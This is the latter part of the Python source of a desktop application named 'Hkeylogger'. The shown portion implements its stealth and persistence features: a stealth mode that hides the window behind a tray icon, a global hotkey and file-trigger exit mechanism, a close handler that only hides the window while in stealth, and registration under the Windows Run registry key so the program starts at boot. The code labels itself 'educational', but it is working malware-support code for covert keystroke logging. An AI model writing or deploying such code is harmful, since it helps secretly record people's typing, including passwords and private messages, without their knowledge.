    def exit_stealth_mode(self):
        """Exit stealth mode and show window"""
        try:
            self.stealth_mode = False
            self.stealth_btn.config(text="STEALTH MODE")
            # Hide exit stealth button
            if hasattr(self, 'exit_stealth_btn'):
                self.exit_stealth_btn.grid_remove()
            self.remove_stealth_hotkey()  # Remove hotkey listener
            self.show_window()
            self.remove_system_tray()
            messagebox.showinfo("Stealth Mode", "Stealth mode disabled. Window restored.")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to exit stealth mode: {str(e)}")
    
    def setup_stealth_hotkey(self):
        """Setup global hotkey to exit stealth mode using Windows API"""
        try:
            import threading
            import time
            
            # Use Windows API for more reliable hotkey registration
            if CTYPES_AVAILABLE:
                try:
                    # Register hotkey using Windows API (MOD_CONTROL | MOD_SHIFT, VK_E)
                    MOD_CONTROL = 0x0002
                    MOD_SHIFT = 0x0004
                    VK_E = 0x45
                    HOTKEY_ID = 1
                    
                    # Register the hotkey
                    result = ctypes.windll.user32.RegisterHotKey(
                        None,  # Window handle (None for global)
                        HOTKEY_ID,
                        MOD_CONTROL | MOD_SHIFT,
                        VK_E
                    )
                    
                    if result:
                        print("Windows hotkey registered successfully (Ctrl+Shift+E)")
                        self.hotkey_registered = True
                        self.hotkey_id = HOTKEY_ID
                        
                        # Use GetAsyncKeyState polling (more reliable than message loop)
                        def hotkey_poll_loop():
                            """Poll for hotkey using GetAsyncKeyState"""
                            last_triggered = 0
                            while self.stealth_mode:
                                try:
                                    VK_CONTROL = 0x11
                                    VK_SHIFT = 0x10
                                    VK_E = 0x45
                                    
                                    ctrl_pressed = ctypes.windll.user32.GetAsyncKeyState(VK_CONTROL) & 0x8000
                                    shift_pressed = ctypes.windll.user32.GetAsyncKeyState(VK_SHIFT) & 0x8000
                                    e_pressed = ctypes.windll.user32.GetAsyncKeyState(VK_E) & 0x8000
                                    
                                    current_time = time.time()
                                    if ctrl_pressed and shift_pressed and e_pressed:
                                        # Prevent multiple triggers (wait 1 second between triggers)
                                        if current_time - last_triggered > 1.0:
                                            if self.stealth_mode:
                                                last_triggered = current_time
                                                threading.Thread(target=self._exit_stealth_direct, daemon=True).start()
                                                break
                                    time.sleep(0.05)  # Check every 50ms
                                except Exception as e:
                                    print(f"Hotkey poll error: {e}")
                                    break
                        
                        threading.Thread(target=hotkey_poll_loop, daemon=True).start()
                    else:
                        print("Failed to register Windows hotkey, using fallback method")
                        self.hotkey_registered = False
                except Exception as e:
                    print(f"Windows API hotkey registration failed: {e}")
                    self.hotkey_registered = False
            else:
                self.hotkey_registered = False
            
            # Always set up file-based exit trigger as backup
            self.exit_trigger_file = os.path.join(os.path.dirname(os.path.abspath(__file__ if not getattr(sys, 'frozen', False) else sys.executable)), "exit_stealth.trigger")
            if os.path.exists(self.exit_trigger_file):
                try:
                    os.remove(self.exit_trigger_file)
                except:
                    pass
            
            # Start monitoring thread for file-based exit
            def monitor_exit_file():
                while self.stealth_mode:
                    try:
                        if os.path.exists(self.exit_trigger_file):
                            try:
                                os.remove(self.exit_trigger_file)
                            except:
                                pass
                            threading.Thread(target=self._exit_stealth_direct, daemon=True).start()
                            break
                        time.sleep(0.3)  # Check every 300ms
                    except:
                        break
            
            threading.Thread(target=monitor_exit_file, daemon=True).start()
            
            print("Stealth exit methods active:")
            if self.hotkey_registered:
                print("  ✓ Hotkey: Ctrl+Shift+E")
            print(f"  ✓ File trigger: Create '{os.path.basename(self.exit_trigger_file)}' in app folder")
            print(f"  ✓ Tray icon: Right-click system tray icon")
        except Exception as e:
            print(f"Error setting up stealth hotkey: {e}")
            import traceback
            traceback.print_exc()
            self.hotkey_registered = False
    
    def _exit_stealth_direct(self):
        """Direct exit stealth mode (called from hotkey thread)"""
        try:
            if not self.stealth_mode:
                return
                
            print("Exiting stealth mode...")
            self.stealth_mode = False
            
            # Use root.after to safely update from any thread
            def restore_window():
                try:
                    # Show window with multiple methods to ensure it works
                    self.root.deiconify()
                    self.root.update_idletasks()
                    self.root.lift()
                    self.root.attributes('-topmost', True)
                    self.root.update()
                    self.root.attributes('-topmost', False)
                    self.root.focus_force()
                    self.root.update()
                    
                    # Update UI
                    self.stealth_btn.config(text="STEALTH MODE")
                    if hasattr(self, 'exit_stealth_btn'):
                        self.exit_stealth_btn.grid_remove()
                    
                    # Remove hotkey and tray
                    self.remove_stealth_hotkey()
                    self.remove_system_tray()
                    
                    # Show message
                    messagebox.showinfo("Stealth Mode", "Stealth mode disabled. Window restored.")
                    
                    print("Stealth mode exited successfully")
                except Exception as e:
                    print(f"Error in restore_window: {e}")
                    import traceback
                    traceback.print_exc()
            
            # Schedule on main thread - use after_idle for immediate execution
            self.root.after_idle(restore_window)
                
        except Exception as e:
            print(f"Error in _exit_stealth_direct: {e}")
            import traceback
            traceback.print_exc()
    
    def remove_stealth_hotkey(self):
        """Remove the stealth mode hotkey"""
        try:
            # Unregister Windows hotkey if registered
            if hasattr(self, 'hotkey_registered') and self.hotkey_registered:
                try:
                    if hasattr(self, 'hotkey_id') and self.hotkey_id:
                        ctypes.windll.user32.UnregisterHotKey(None, self.hotkey_id)
                        print("Hotkey unregistered")
                except:
                    pass
            
            # Stop pynput listener if exists
            if hasattr(self, 'hotkey_listener') and self.hotkey_listener:
                try:
                    self.hotkey_listener.stop()
                    self.hotkey_listener = None
                except:
                    pass
        except Exception as e:
            print(f"Error removing hotkey: {e}")
    
    def hide_window(self):
        """Hide the main window"""
        try:
            self.root.withdraw()  # Hide window
        except Exception as e:
            print(f"Error hiding window: {e}")
    
    def show_window(self):
        """Show the main window"""
        try:
            self.root.deiconify()  # Show window
            self.root.lift()  # Bring to front
            self.root.focus_force()  # Force focus
            # Make sure exit stealth button is visible if in stealth mode
            if self.stealth_mode and hasattr(self, 'exit_stealth_btn'):
                self.exit_stealth_btn.grid()
        except Exception as e:
            print(f"Error showing window: {e}")
    
    def setup_system_tray(self):
        """Setup system tray icon for stealth mode"""
        try:
            # Try to use pystray for system tray
            try:
                import pystray
                from PIL import Image, ImageDraw
                
                # Create a more visible icon (bright orange/red circle)
                image = Image.new('RGB', (64, 64), color='#1a1a1a')
                draw = ImageDraw.Draw(image)
                # Draw a bright orange/red circle that's more visible
                draw.ellipse([12, 12, 52, 52], fill='#FF6600', outline='#FF3300', width=3)
                # Add a small "H" in the center for identification
                try:
                    draw.text((26, 20), "H", fill='white')
                except:
                    pass
                
                # Create menu with clear options - make Exit Stealth more prominent
                menu = pystray.Menu(
                    pystray.MenuItem("Show Window", self.show_window),
                    pystray.MenuItem(">>> EXIT STEALTH MODE <<<", self.exit_stealth_mode),
                    pystray.MenuItem("(Or press Ctrl+Shift+E)", None, enabled=False),
                    pystray.MenuItem("Exit Application", self.quit_app)
                )
                
                # Create tray icon with helpful tooltip
                self.tray_icon = pystray.Icon("Hkeylogger", image, "Hkeylogger - Press Ctrl+Shift+E or Right-click to Exit Stealth", menu)
                
                # Run in separate thread - use daemon=False to keep it alive
                import threading
                def run_tray():
                    try:
                        self.tray_icon.run()
                    except Exception as e:
                        print(f"Tray icon error: {e}")
                
                tray_thread = threading.Thread(target=run_tray, daemon=False)
                tray_thread.start()
            except ImportError:
                # Fallback: just hide window, no tray icon
                print("pystray not available. Window hidden but no tray icon.")
                print("You can still exit stealth mode by pressing Ctrl+Shift+E")
            except Exception as e:
                print(f"Error setting up tray: {e}")
        except Exception as e:
            print(f"Error in setup_system_tray: {e}")
    
    def remove_system_tray(self):
        """Remove system tray icon"""
        try:
            if self.tray_icon:
                self.tray_icon.stop()
                self.tray_icon = None
        except Exception as e:
            print(f"Error removing tray: {e}")
    
    def quit_app(self):
        """Quit application"""
        try:
            if self.is_logging:
                self.stop_logging()
            self.remove_system_tray()
            self.root.quit()
            self.root.destroy()
        except:
            pass
    
    def add_to_startup(self):
        """Add application to Windows startup (for educational demonstration)"""
        try:
            if not CTYPES_AVAILABLE:
                return False
            
            import winreg
            
            # Get the path to the executable or script
            if getattr(sys, 'frozen', False):
                app_path = sys.executable
            else:
                app_path = os.path.abspath(__file__)
                app_path = f'"{sys.executable}" "{app_path}"'
            
            # Add to startup registry
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE
            )
            winreg.SetValueEx(key, "Hkeylogger", 0, winreg.REG_SZ, app_path)
            winreg.CloseKey(key)
            return True
        except Exception as e:
            print(f"Error adding to startup: {e}")
            return False
    
    def remove_from_startup(self):
        """Remove application from Windows startup"""
        try:
            if not CTYPES_AVAILABLE:
                return False
            
            import winreg
            
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE
            )
            try:
                winreg.DeleteValue(key, "Hkeylogger")
            except:
                pass
            winreg.CloseKey(key)
            return True
        except Exception as e:
            print(f"Error removing from startup: {e}")
            return False
    
    def toggle_startup(self):
        """Toggle Windows startup registration"""
        try:
            if not self.startup_enabled:
                if messagebox.askyesno("Startup Registration", 
                    "This will add Hkeylogger to Windows startup.\n\n"
                    "EDUCATIONAL PURPOSE ONLY!\n\n"
                    "The app will start automatically when Windows boots.\n\n"
                    "Add to startup?"):
                    if self.add_to_startup():
                        self.startup_enabled = True
                        messagebox.showinfo("Success", "Added to Windows startup.")
                    else:
                        messagebox.showerror("Error", "Failed to add to startup.")
            else:
                if messagebox.askyesno("Remove Startup", "Remove from Windows startup?"):
                    if self.remove_from_startup():
                        self.startup_enabled = False
                        messagebox.showinfo("Success", "Removed from Windows startup.")
                    else:
                        messagebox.showerror("Error", "Failed to remove from startup.")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to toggle startup: {str(e)}")
    
    def on_closing(self):
        """Handle window closing"""
        try:
            if self.stealth_mode:
                # In stealth mode, just hide instead of closing
                self.hide_window()
                return
            
            if self.is_logging:
                if messagebox.askyesno("Quit", "Logging is active. Stop logging and quit?"):
                    self.stop_logging()
                    self.remove_stealth_hotkey()
                    self.remove_system_tray()
                    self.root.destroy()
            else:
                self.remove_stealth_hotkey()
                self.remove_system_tray()
                self.root.destroy()
        except:
            try:
                self.root.destroy()
            except:
                pass

def main():
    """Main entry point"""
    root = None
    try:
        # Create root window
        try:
            root = tk.Tk()
        except Exception as e:
            print(f"Failed to create root window: {e}")
            input("Press Enter to exit...")
            return
        
        # Create application
        try:
            app = HKeylogger(root)
        except Exception as e:
            error_msg = f"Failed to initialize application: {e}"
            print(error_msg)
            try:
                import traceback
                traceback.print_exc()
            except:
                pass
            try:
                if root:
                    messagebox.showerror("Initialization Error", error_msg)
            except:
                pass
            if root:
                root.destroy()
            input("Press Enter to exit...")
            return
        
        # Set close protocol
        try:
            root.protocol("WM_DELETE_WINDOW", app.on_closing)
        except:
            pass
        
        # Start main loop
        try:
            root.mainloop()
        except KeyboardInterrupt:
            print("\nApplication interrupted by user")
        except Exception as e:
            print(f"Error in main loop: {e}")
    except KeyboardInterrupt:
        print("\nApplication interrupted by user")
    except Exception as e:
        error_msg = f"Fatal error: {e}"
        print(error_msg)
        try:
            import traceback
            traceback.print_exc()
        except:
            pass
        try:
            if root:
                messagebox.showerror("Fatal Error", error_msg)
        except:
            pass
        finally:
            try:
                if root:
                    root.destroy()
            except:
                pass
            input("Press Enter to exit...")

if __name__ == "__main__":
    # Wrap everything in a try-except to catch any unhandled exceptions
    try:
        main()
    except SystemExit:
        pass
    except Exception as e:
        error_msg = f"Unhandled exception: {e}"
        print(error_msg)
        try:
            import traceback
            traceback.print_exc()
        except:
            pass
        try:
            # Try to show error in messagebox if possible
            import tkinter.messagebox as mb
            mb.showerror("Fatal Error", error_msg)
        except:
            pass
        input("Press Enter to exit...")
